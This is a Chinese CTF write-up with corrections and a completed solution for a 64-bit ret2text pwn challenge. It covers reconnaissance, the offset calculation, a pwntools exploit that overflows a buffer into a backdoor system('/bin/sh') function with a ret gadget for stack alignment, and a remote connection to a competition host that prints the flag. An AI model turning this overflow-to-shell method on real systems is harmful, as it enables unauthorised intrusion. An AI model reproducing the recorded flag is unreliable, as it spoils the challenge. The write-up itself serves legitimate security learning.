1.先查看该文件类型并且查看有什么漏洞

**file pwn1 \&\& checksec --file=pwn1**

file pwn1：查看这个文件的真实类型。会告诉我们它是 64 位还是 32 位、是不是动态链接——这直接决定后面用 p64 还是 p32、偏移是 72 还是别的数。

\&\&：连接符，意思是“左边成功后才执行右边”。这是比 ; 更稳妥的写法——如果 file 出错了，就不浪费下一步。

checksec --file=pwn1：检查程序开了哪些保护（Canary / NX / PIE / RELRO）。



2\.运行该程序，光标暂停在第二行，输入一串字符后自动退出



3\.找到一个蕴含T的错误位置来查看

nm pwn1 | grep ‘ T ’



4\.反预编pwn1，找到错误的地方，然后grep找到礼物里面的20个A

4005ba:  mov $0x400694,%edi    ← 把地址 0x400694 装进 rdi（第一个参数寄存器）

4005bf:  call  puts@plt        ← 打印 0x400694 处的字符串（打招呼用）

4005c4:  mov $0x4006a6,%edi    ← 再把地址 0x4006a6 装进 rdi

4005ce:  call  system@plt      ← system("那个地址的字符串") ←★ 就是它

---

## 批注与勘误（<font color="#c0392b">红色 = 原文的错误纠正</font>，<font color="#2980b9">蓝色 = 补充的内容</font>）

### 第 1 步批注

<font color="#2980b9">补充：这一步的输出里还有两项值得记进 wp——**not stripped**（函数名没被抹掉，所以第 3 步能用 `nm` 直接看到 `gift`/`vuln` 这些名字）和 **No PIE**（地址固定，攻击数据里可以直接写死地址）。checksec 的完整结论应写成：64 位 / Partial RELRO / No canary / NX enabled / No PIE / not stripped。另外第 1 步写的"偏移是 72 还是别的数"，本题实际是 **24**，后面第 5 步会算。</font>

### 第 2 步批注

<font color="#2980b9">补充：运行程序看到输出就退出，说明程序不等你输入，行为存疑。此时正确的处理是**不猜**，直接进第 3、4 步看程序内部（函数表 + 反汇编）。wp 里最好把观察到的原文 `cczzyhyyzyq` / `Welcom new to NSS` 记下来，后面第 8 步解释它会再次出现。</font>

### 第 3 步勘误

<font color="#c0392b">原文"找到一个蕴含T的**错误位置**"表述有误：`T` 不是错误标记，它是 `nm` 输出里符号类型的缩写，**T = Text 段，表示"程序自己定义的、可执行的函数"**。这一步的目的不是找错误，而是**列出程序自己定义的函数，找名字可疑的**（本题找到了 `gift` 和 `vuln`）。</font>

<font color="#c0392b">命令里的引号必须是半角单引号：`nm pwn1 | grep ' T '`（原文里是中文引号 ' T '，真在终端执行会匹配失败）。另外 `|` 前后记得打空格，中文输入法状态下容易敲成全角字符，也会导致命令不识别。</font>

### 第 4 步勘误

<font color="#c0392b">原文"**反预编**"是笔误，正确说法是**反汇编**（disassemble），命令是 `objdump -d pwn1`，配合 `grep -A 20 '<gift>:'` 只看 gift 函数的函数体。</font>

<font color="#c0392b">"找到**错误的地方**"不对：上面这 4 行汇编来自 **gift 函数**，它是程序里的**现成后门**，不是漏洞。真正的**漏洞在 vuln 函数**里（见下面第 5 步补充）。两个函数的分工要分清：`vuln` = 漏洞（入口），`gift` = 后门（跳转目标）。</font>

<font color="#c0392b">"grep 找到礼物里面的 20 个 A"这句理解反了：`grep -A 20` 里的 `-A 20` 意思是"匹配行**之后**多显示 20 行"（A = After），和字符 A 没有任何关系。</font>

<font color="#2980b9">补充：这 4 行汇编的正确读法——`gift` 函数先把两个字符串地址依次装进 `rdi`（第一个参数寄存器），再分别 `call puts@plt`（打印字符串）和 `call system@plt`（执行系统命令）。`mov $0x4006a6,%edi` + `call system@plt` 连起来就是 `system("某个字符串")`，参数是**写死的**——所以只要能让程序跳到 `gift` 的开头（地址 `0x4005b6`，由 `nm pwn1 | grep gift` 查得），它就自动帮我们拿 shell，连参数都不用我们装。</font>

---

## 补全：第 5 步之后的关键流程（<font color="#2980b9">以下全部为补充内容</font>）

### 5. 看 vuln 函数，静态算出偏移

```bash
objdump -d pwn1 | grep -A 20 '<vuln>:'
```

关键指令：

```
4005da:  sub  $0x10,%rsp          ← 只给局部变量留 16 字节空间
4005de:  lea  -0x10(%rbp),%rax    ← buf 的位置 = rbp-0x10，即 buf 只有 16 字节
4005e2:  mov  $0x64,%edx          ← 第三个参数 = 0x64 = 100
4005ef:  call read@plt            ← read(0, buf, 100)：往 16 字节盒子里读 100 字节！
```

**偏移计算**：buf 16 字节 + 保存的旧 RBP 8 字节 = **24 字节**。即 payload 的第 25 字节起，正好覆盖返回地址。（64 位程序：偏移 = buf 大小 + 8；本题不需要 gdb 瞎测，反汇编直接算出来。）

### 6. 验证 gift 的参数确实是 /bin/sh

```bash
ROPgadget --binary pwn1 --string '/bin/sh'
```

输出 `0x4006a6 : /bin/sh`，和反汇编里 `mov $0x4006a6,%edi` 对上——铁证 `gift` = 现成的 `system("/bin/sh")`。做题要讲证据，不能猜。

### 7. 第一版 exploit（失败，但失败得有价值）

```bash
cat > exploit.py << EOF
from pwn import *
context.arch = "amd64"
p = process("./pwn1")
payload = b"A" * 24 + p64(0x4005b6)
p.sendline(payload)
p.interactive()
EOF
```

现象：打出 `Welcom new to NSS`（这是 gift 里那条 puts 打的——**说明劫持成功、CPU 确实跳进了 gift**），随后进程 `exit code -11 (SIGSEGV)` 崩溃。

**诊断**：64 位的 `system()` 内部要求栈按 16 字节对齐。`main → ret → gift → call system` 这条路径走下来，栈恰好歪了 8 字节，system 一进去就崩。这是 64 位 Pwn 的经典坑（movaps 对齐）。

### 8. 垫一块 ret gadget 修复对齐

```bash
ROPgadget --binary pwn1 | grep ' : ret$'
```

找到干净的单条 `ret`：`0x400451`。payload 改成三段：

```python
payload = b"A" * 24 + p64(0x400451) + p64(0x4005b6)
```

原理：`main` 的 ret 跳去 `0x400451` 时栈歪 8 字节；`0x400451` 上只有一句 `ret`，执行它等于"空转"一次、把栈多弹 8 字节，歪掉的部分补平，再从栈上取出下一个地址（gift），system 拿到的栈就是对齐的。

### 9. 本地打穿

跑 `python3 exploit.py`，光标停住后**亲手敲 `id` 回车**（用交互模式而不是脚本自动发命令，避免 payload 和命令被同一次 read 一口吞掉），输出 `uid=1000(kali)`，shell 到手。

### 10. 转远程靶机拿 flag

NSSCTF 题目页开启实例，拿到 `node4.anna.nssnode.cn:24428`。脚本只改一行：

```python
p = remote("node4.anna.nssnode.cn", 24428)   # 原来是 p = process("./pwn1")
```

其余完全不变（远程跑的是同一个程序，No PIE 所以地址一样）。运行后进交互模式，先 `ls` 看到根目录下有个 `flag` 文件，再 `cat flag`：

```
NSSCTF{dbbfdc2d-0dfb-4f2b-b8d3-9462878244d5}
```

回题目页面提交，本题通过。

### 11. 复盘：这道题的可复用方法论

| 步骤 | 命令/动作 | 产出 |
|---|---|---|
| 侦察 | `file` + `checksec` | 位数、保护开关 → 决定打法 |
| 摸底 | 直接运行 | 观察程序行为 |
| 查函数表 | `nm pwn1 \| grep ' T '` | 找到 gift（后门）、vuln（漏洞） |
| 读反汇编 | `objdump -d \| grep -A 20` | 算出偏移 24，确认 gift 是完整后门 |
| 验证参数 | `ROPgadget --string` | 0x4006a6 = /bin/sh |
| 攻击与修复 | 垫 ret gadget | 栈对齐修复 → shell |
| 转远程 | `remote(主机, 端口)` | 同一手法打真靶机 → flag |

**两个踩过的坑**：① `read(0,buf,100)` 一次可能吞掉连发的好几行数据，本地调试用 `p.interactive()` 亲手喂命令最稳；② 命令开头混入多余字符（如 `~cat`）会让整条命令作废，看到 `Command not found` 先检查命令拼写和首尾字符。







